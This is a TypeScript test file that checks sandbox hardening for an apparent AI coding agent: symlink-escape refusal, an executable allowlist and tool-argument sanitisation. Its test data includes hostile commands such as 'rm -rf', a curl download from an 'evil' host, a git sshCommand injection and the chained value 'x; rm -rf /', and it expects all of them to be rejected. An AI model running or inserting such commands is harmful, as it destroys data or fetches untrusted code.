/**
 * SA4E-411 DEV-FIX-2 — reproduction tests for SEC-01 (dangling symlink),
 * SEC-04 (executable allowlist), SEC-05 (sanitized path / free-text).
 * Written BEFORE the fixes: each must be RED on the pre-fix code.
 */
import { describe, it, expect, beforeEach } from 'vitest';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { PatchProtocol, sha256Hex, EMPTY_HASH, type PatchIo } from '../patch-protocol.js';
import { buildArgVector, resolveWorkspacePath, SandboxViolationError } from '../sandbox.js';
import { validateToolArgs } from '../tool-schemas.js';

function makeIo(workspaceRoot: string): PatchIo {
  return {
    workspaceId: 'ws',
    workspaceRoot,
    fileExists: async (a) => fs.existsSync(a),
    readContent: async (a) => fs.readFileSync(a, 'utf8'),
    sha256: sha256Hex,
    applyDiff: (_o, d) => d,
    writeContent: async (a, c) => fs.writeFileSync(a, c, 'utf8'),
  };
}

/** File symlinks need privilege on Windows; returns false when the OS refuses. */
function tryFileSymlink(target: string, link: string): boolean {
  try {
    fs.symlinkSync(target, link, 'file');
    return true;
  } catch {
    return false;
  }
}

/**
 * Create a genuinely dangling directory junction on Windows:
 * mkdir target → bind junction to it → remove target (junction now dangles).
 * Returns false only when the sandbox forbids creating junctions (EPERM/EACCES).
 */
function tryDanglingJunction(target: string, link: string): boolean {
  fs.mkdirSync(target, { recursive: true });
  try {
    fs.symlinkSync(target, link, 'junction');
    return true;
  } catch (err) {
    const code = (err as NodeJS.ErrnoException).code;
    if (code === 'EPERM' || code === 'EACCES') return false;
    throw err;
  } finally {
    fs.rmSync(target, { recursive: true, force: true });
  }
}

describe('SEC-01 dangling symlink on creation patch', () => {
  let ws: string;
  let outside: string;
  beforeEach(() => {
    ws = fs.mkdtempSync(path.join(os.tmpdir(), 'fix2-ws-'));
    outside = fs.mkdtempSync(path.join(os.tmpdir(), 'fix2-out-'));
  });

  const creation = (filePath: string) => ({
    workspaceId: 'ws', baseRevision: 'c1', filePath,
    originalContentHash: EMPTY_HASH, diff: 'x', expectedNewHash: sha256Hex('x'),
  });

  it('refuses to write through a dangling symlink pointing outside the workspace', async (ctx) => {
    const target = path.join(outside, 'new.txt'); // does not exist → dangling
    if (!tryFileSymlink(target, path.join(ws, 'link.txt'))) ctx.skip(); // EPERM without Developer Mode
    const r = await new PatchProtocol(makeIo(ws)).validateAndApply(creation('link.txt'));
    expect(r.applied).toBe(false);
    expect(r.rejected).toBe('SYMLINK_ESCAPE_FORBIDDEN');
    expect(fs.existsSync(target)).toBe(false);
  });

  it('refuses a dangling directory junction used as the target entry (runs without privilege)', async (ctx) => {
    const dangling = path.join(outside, 'does-not-exist');
    if (!tryDanglingJunction(dangling, path.join(ws, 'link'))) {
      ctx.skip(); // Restricted Windows sandbox blocks fs.symlinkSync(..., 'junction') with EPERM
    }
    const r = await new PatchProtocol(makeIo(ws)).validateAndApply(creation('link'));
    expect(r.applied).toBe(false);
    expect(r.rejected).toBe('SYMLINK_ESCAPE_FORBIDDEN');
    expect(fs.existsSync(dangling)).toBe(false);
  });

  it('resolveWorkspacePath fails closed with SYMLINK_ESCAPE_FORBIDDEN on unresolvable targets (sandbox-safe SEC-01)', () => {
    expect(() => resolveWorkspacePath(ws, 'missing-target')).toThrow(SandboxViolationError);
    expect(() => resolveWorkspacePath(ws, 'missing-target')).toThrow(/SYMLINK_ESCAPE_FORBIDDEN/);
  });

  it('refuses a self-referencing (loop) symlink', async (ctx) => {
    if (!tryFileSymlink(path.join(ws, 'loop.txt'), path.join(ws, 'loop.txt'))) ctx.skip();
    const r = await new PatchProtocol(makeIo(ws)).validateAndApply(creation('loop.txt'));
    expect(r.rejected).toBe('SYMLINK_ESCAPE_FORBIDDEN');
  });

  it('still creates a genuinely absent file inside the workspace', async () => {
    const r = await new PatchProtocol(makeIo(ws)).validateAndApply(creation('fresh.txt'));
    expect(r.applied).toBe(true);
    expect(fs.readFileSync(path.join(ws, 'fresh.txt'), 'utf8')).toBe('x');
  });
});

describe('SEC-04 executable allowlist in buildArgVector', () => {
  it.each([
    ['bash', ['-c', 'rm -rf x']],
    ['curl', ['http://evil/x', '-o', 'y']],
    ['sh', ['script']],
    ['/usr/bin/git', ['status']],
    ['./git', ['status']],
  ])('rejects %s', (exe, args) => {
    expect(() => buildArgVector(exe, args as string[])).toThrow(SandboxViolationError);
    try {
      buildArgVector(exe, args as string[]);
    } catch (e) {
      expect((e as SandboxViolationError).rule).toBe('EXECUTABLE_NOT_ALLOWED');
    }
  });

  it.each([
    ['node', ['--eval', 'process.exit(1)']],
    ['node', ['-e', '1']],
    ['python', ['-c', 'print(1)']],
    ['git', ['-c', 'core.sshCommand=x', 'fetch']],
    ['npm', ['exec', 'evil']],
    // SA4E-445: npx may run LOCAL binaries only — no ad-hoc package installs.
    ['npx', ['-p', 'typescript', 'tsc']],
    ['npx', ['--package=typescript', 'tsc']],
    ['npx', ['--call', 'rm -rf x']],
  ])('rejects dangerous flag for %s %j', (exe, args) => {
    expect(() => buildArgVector(exe, args)).toThrow(/DANGEROUS_ARG_FORBIDDEN/);
  });

  it('accepts allowlisted tools (also with .cmd/.exe suffix)', () => {
    expect(buildArgVector('npm', ['test']).args).toEqual(['test']);
    expect(buildArgVector('git.exe', ['diff', 'HEAD', 'a.ts'], 1).args).toEqual(['diff', '--', 'HEAD', 'a.ts']);
    expect(buildArgVector('node', ['script.js']).executable).toBe('node');
    // SA4E-445: npx tsc / npx vitest (local binaries) are allowed.
    expect(buildArgVector('npx', ['tsc', '--noEmit']).executable).toBe('npx');
    // .cmd suffix is accepted (validated as npx) but the original name is returned.
    expect(() => buildArgVector('npx.cmd', ['vitest', 'run'])).not.toThrow();
    expect(buildArgVector('npx.cmd', ['vitest', 'run']).executable).toBe('npx.cmd');
  });
});

describe('SEC-05 validateToolArgs sanitized + free-text', () => {
  it('keeps file_path in sanitized (get_file_skeleton, read_code_block)', () => {
    const a = validateToolArgs('get_file_skeleton', { file_path: 'src/a.ts' });
    expect(a.valid).toBe(true);
    expect(a.sanitized.file_path).toBe('src/a.ts');
    const b = validateToolArgs('read_code_block', { file_path: 'src/b.ts', start_line: 1, end_line: 5 });
    expect(b.sanitized.file_path).toBe('src/b.ts');
  });

  it('normalises backslashes in relative paths', () => {
    const r = validateToolArgs('get_file_skeleton', { file_path: 'src\\sub\\a.ts' });
    expect(r.valid).toBe(true);
    expect(r.sanitized.file_path).toBe('src/sub/a.ts');
  });

  it('does not block legitimate free-text such as foo(bar) or a[0]', () => {
    for (const query of ['foo(bar)', 'a[0]']) {
      const r = validateToolArgs('search_symbols', { query });
      expect(r.valid, query).toBe(true);
      expect(r.sanitized.query).toBe(query);
    }
  });

  it('still blocks command-chaining in free-text and rejects NUL / Windows absolute paths', () => {
    expect(validateToolArgs('search_symbols', { query: 'x; rm -rf /' }).valid).toBe(false);
    expect(validateToolArgs('get_file_skeleton', { file_path: 'a\0.ts' }).errors.join()).toMatch(/NUL/);
    expect(validateToolArgs('get_file_skeleton', { file_path: 'C:\\x' }).errors.join()).toMatch(/absolute/);
  });
});
